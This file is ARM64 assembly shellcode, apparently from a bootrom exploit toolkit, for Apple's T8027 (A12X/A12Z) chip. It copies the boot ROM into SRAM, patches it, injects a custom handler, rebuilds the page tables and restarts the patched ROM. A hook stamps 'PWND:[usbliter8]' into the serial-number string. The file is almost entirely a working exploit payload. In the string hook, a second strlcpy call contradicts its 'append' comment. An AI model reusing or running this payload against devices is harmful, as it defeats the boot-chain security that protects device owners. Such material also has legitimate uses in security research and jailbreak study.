/*
 * T8027 (A12X / A12Z) ROM-restart shellcode.
 *
 * Mechanism identical to t8030_shellcode/start.S (M2 §2); every address
 * comes from offsets.h and every address in offsets.h is a T8027 value.
 *
 *   0x19C030000 (+0x3A0000) - LOAD AREA
 *   0x19C3D0000 (+0x4000)   - TTBR          (level-2 table)
 *   0x19C3D4000 (+0x4000)   - ROM PTEs      (level-3 table)
 *   0x19C3D8000 (+0x28000)  - ROM copy      (flush against SRAM_END)
 *
 * What runs here, in order (M2 §2):
 *   1 copy the ROM into SRAM and patch the copy (patch.c)
 *   2 copy the trampoline and the injected handler into the copy's window
 *   3 drop the MMU, stage the ROM's own boot trampoline at start+0x800,
 *     re-enable the MMU and branch to the local copy of the trampoline
 *   4 the trampoline builds the translation regime that maps the SRAM copy
 *     back to 0x100000000 and re-enters the ROM from its reset vector
 */

#include "offsets.h"

.text

.globl start
start:
    msr DAIFSet, #3

    ldr x0, =NEW_SP
    mov sp, x0

    /* ROM copy: ROM_NEW_PA <- ROM_BASE, ROM_SIZE bytes */
    ldr x0, =ROM_NEW_PA
    ldr x1, =ROM_BASE
    ldr x2, =ROM_SIZE

    ldr x8, =MEMCPY
    blr x8

    bl  _rom_patchup

    /* trampoline section -> ROM_NEW_PA + ROM_SIZE + TRAMP_OFF */
    adr x0, start
    ldr x1, =section$start$__TEXT$__tramp
    ldr x2, =section$end$__TEXT$__tramp
    sub x2, x2, x1
    add x1, x1, x0
    ldr x0, =(ROM_NEW_PA + ROM_SIZE + TRAMP_OFF)
    mov x19, x0

    ldr x8, =MEMCPY
    blr x8

    /* injected handler -> ROM_NEW_PA + ROM_SIZE + HANDLER_OFF.
     * handler_len is the literal slot at the end of the shellcode image;
     * the exploit writes the aligned handler size into it. */
    // I hate this assembler
    // adr xN, text_addr - yay!
    // adr xN, data_addr - nay!
    adrp x1, handler_len@page
    add  x1, x1, handler_len@pageoff
    ldr w2, [x1]        // size of our custom handler
    add x1, x1, #0x10   // this will be the actual handler text
    ldr x0, =(ROM_NEW_PA + ROM_SIZE + HANDLER_OFF)

    ldr x8, =MEMCPY
    blr x8

    /* Drop the MMU so the copy at ROM_NEW_PA can be read with the
     * boot trampoline's own physical addressing. */
    mrs x0, sctlr_el1
    and x0, x0, #~0x1
    msr sctlr_el1, x0

    dsb sy
    isb

    /* Stage the ROM's own boot trampoline at start+0x800.
     * BOOT_TRAMP_LEN is 0x500 on T8027 (the ROM's own staging copy length),
     * so the shellcode image itself must stay below 0x800. */
    adr x0, start
    add x0, x0, #0x800
    ldr x1, =BOOT_TRAMP
    ldr x2, =BOOT_TRAMP_LEN
    mov x20, x0

    ldr x8, =MEMCPY
    blr x8

    ic iallu
    dsb sy
    isb

    mrs x0, sctlr_el1
    orr x0, x0, 0x1
    msr sctlr_el1, x0

    dsb sy
    isb

    mov x0, x19
    br  x20

.section __TEXT, __tramp
.globl _tramp
_tramp:
    /* VBAR = our own VA + 0x200, i.e. where .org 0x200 put vbar_vect */
    adr x0, _tramp
    ldr x1, rom_pa
    sub x0, x0, x1
    mov x1, ROM_BASE
    add x0, x0, x1
    msr vbar_el1, x0

    ldr x0, =NEW_SP
    mov sp, x0

    bl  _tt_make

    /* MAIR / TCR / SCTLR are the T8027 ROM's own build constants, byte
     * identical to T8030's (M2 §8.1): 0xFF04, 0x1659CA51C, 0x048D520D.
     * SCTLR has EnIB clear, which is what makes the restarted ROM's
     * pacibsp/retab behave as NOPs until it re-enables EnIB at
     * 0x100001D1C (M1 §5.2, M2 §8.2). */
    ldr x0, mair_val
    msr mair_el1, x0

    ldr x0, tcr_val
    msr tcr_el1, x0

    ldr x0, ttbr_val
    msr ttbr0_el1, x0
    isb

    dsb sy
    tlbi vmalle1
    dsb sy
    isb

    ldr x0, sctlr_val
    msr sctlr_el1, x0

    dsb sy
    isb

    mov x8, ROM_BASE
    br  x8

.balign 8
ttbr_val:
    .8byte TTBR_BASE

mair_val:
    .8byte 0x0000FF04

tcr_val:
    .8byte 0x1659CA51C

sctlr_val:
    .8byte 0x48D520D

rom_pa:
    .8byte ROM_NEW_PA

/* C2's replacement for the restarted ROM's identity map of ROM_BASE:
 * point the ROM's own level-2 entry at our level-3 table instead.  Index
 * ROM_BASE / L1_PAGE_SIZE = 0x80, byte offset 0x400 into the ROM's table
 * at SRAM_BASE (data sheet D4 / E5; M1 §6.2). */
.globl _restore_rom_table
_restore_rom_table:
    ldr x0, rom_pte_base
    orr x0, x0, #3

    ldr x1, ttbr_base
    str x0, [x1, (ROM_BASE / L1_PAGE_SIZE * 8)]

    ret

.balign 8
rom_pte_base:
    .8byte ROM_PTE_BASE

ttbr_base:
    .8byte SRAM_BASE

/* C4's replacement for the serial-number strlcpy at ROM+0x68C0: let the
 * ROM write its own string, then append ours. */
.globl _add_pwnd_hook
_add_pwnd_hook:
    stp x19, x20, [sp, #-0x10]!
    stp x29, x30, [sp, #-0x10]!
    mov x29, sp

    mov x19, x0

    ldr x8, strlcpy_addr
    blr x8

    mov x0, x19
    adr x1, pwnd_str
    mov w2, #127
    mov w3, #127
    ldr x8, strlcpy_addr
    blr x8

    ldp x29, x30, [sp], #0x10
    ldp x19, x20, [sp], #0x10
    ret

.balign 8
strlcpy_addr:
    .8byte STRLCPY

pwnd_str:
    .asciz " PWND:[usbliter8]"

.balign 4
return_to_rom_va:
    mrs x0, elr_el1
    ldr x1, rom_pa
    sub x0, x0, x1
    mov x1, ROM_BASE
    add x0, x0, x1
    msr elr_el1, x0
    eret

.org 0x200
vbar_vect:
    b   return_to_rom_va

.data
handler_len:
    .4byte 0xDEADDEAD   // populated dynamically by the exploit

.balign 16
handler_start:
